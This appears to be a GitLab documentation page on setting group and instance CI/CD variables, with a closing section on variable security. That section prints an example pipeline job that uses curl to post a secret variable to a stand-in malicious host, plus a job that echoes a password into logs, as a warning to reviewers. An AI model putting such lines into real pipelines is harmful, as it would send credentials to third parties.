---
title: "CI/CD variables: For a group (cont. 1)"
category: ci
audience: agent
tags: ["gitlab"]
source_url: https://docs.gitlab.com/ci/variables
last_reviewed: 2026-10-06
verified_against: "docs.gitlab.com latest (NOT pinned to 18.11.11-ee) 2026-10-06"
task: "Use CI/CD variables: For a group (cont. 1)."
relates_to: ["gitlab-ci-variables", "gitlab-ci-variables-2", "gitlab-ci-variables-4"]
---

# CI/CD variables

> Source: https://docs.gitlab.com/ci/variables · Verified against: docs.gitlab.com latest (NOT pinned to 18.11.11-ee) 2026-10-06 · Last reviewed: 2026-10-06 · Task: Use CI/CD variables: For a group (cont. 1).

## For a group (cont. 1)

1. In the top bar, select **Search or go to** and find your group.
1. In the left sidebar, select **Settings** > **CI/CD**.
1. Expand **Variables**.
1. To the right of the variable, select **Edit** ({{< icon name="pencil" >}}).
1. For **Environment scope**, select **All (default)** (`*`), a specific [environment](../environments/_index.md),
   or a wildcard environment scope.

## For an instance

{{< details >}}

- Tier: Free, Premium, Ultimate
- Offering: GitLab Self-Managed, GitLab Dedicated

{{< /details >}}

{{< history >}}

- Default visibility [changed](https://gitlab.com/gitlab-org/gitlab/-/merge_requests/195494) from **Visible** to **Masked** in GitLab 18.3.
- **Masked and hidden** option [introduced](https://gitlab.com/gitlab-org/gitlab/-/issues/592708) in GitLab 19.0.

{{< /history >}}

You can make a CI/CD variable available to all projects and groups in a GitLab instance.

Prerequisites:

- You must have administrator access to the instance.

To add an instance variable:

1. In the upper-right corner, select **Admin**.
1. In the left sidebar, select **Settings** > **CI/CD**.
1. Expand **Variables**.
1. Select **Add variable** and fill in the details:
   - **Key**: Must be one line, with no spaces, using only letters, numbers, or `_`.
   - **Value**: The value is limited to 10,000 characters, but also bounded by any limits in the
     runner's operating system. No other limitations if **Visibility** set to **Visible**.
   - **Type**: `Variable` (default) or `File`.
   - **Protect variable** Optional. If selected, the variable is only available in pipelines
     that run on protected branches or tags.
   - **Visibility**: Select **Visible**, **Masked** (default), or **Masked and hidden**.
   - **Expand variable reference**: Optional. If selected, the variable can reference another variable.
     It is not possible to reference another variable if **Visibility** is set to **Masked** or **Masked and hidden**.

Alternatively, instance variables can be added [by using the API](../../api/instance_level_ci_variables.md).

## CI/CD variable security

Code pushed to the `.gitlab-ci.yml` file could compromise your variables. Variables could
be accidentally exposed in a job log, or maliciously sent to a third party server.

Review all merge requests that introduce changes to the `.gitlab-ci.yml` file before you:

- [Run a pipeline in the parent project for a merge request submitted from a forked project](../pipelines/merge_request_pipelines.md#run-pipelines-in-the-parent-project).
- Merge the changes.

Review the `.gitlab-ci.yml` file of imported projects before you add files or run pipelines against them.

The following example shows malicious code in a `.gitlab-ci.yml` file:

```yaml
accidental-leak-job:
  script:                                         # Password exposed accidentally
    - echo "This script logs into the DB with $USER $PASSWORD"
    - db-login $USER $PASSWORD

malicious-job:
  script:                                         # Secret exposed maliciously
    - curl --request POST --data "secret_variable=$SECRET_VARIABLE" "https://maliciouswebsite.abcd/"
```

To help reduce the risk of accidentally leaking secrets through scripts like in `accidental-leak-job`,
all variables containing sensitive information should always be masked in job logs.
You can also [limit a variable to protected branches and tags only](#protect-a-cicd-variable).

Alternatively, [connect with an external secrets management provider](../secrets/_index.md)
to store and retrieve secrets.

Malicious scripts like in `malicious-job` must be caught during the review process.
Reviewers should never trigger a pipeline when they find code like this, because
malicious code can compromise both masked and protected variables.

Variable values are encrypted using [`aes-256-cbc`](https://en.wikipedia.org/wiki/Advanced_Encryption_Standard)
and stored in the database. This data can be read and decrypted with a
valid [secrets file](../../administration/backup_restore/troubleshooting_backup_gitlab.md#when-the-secrets-file-is-lost).
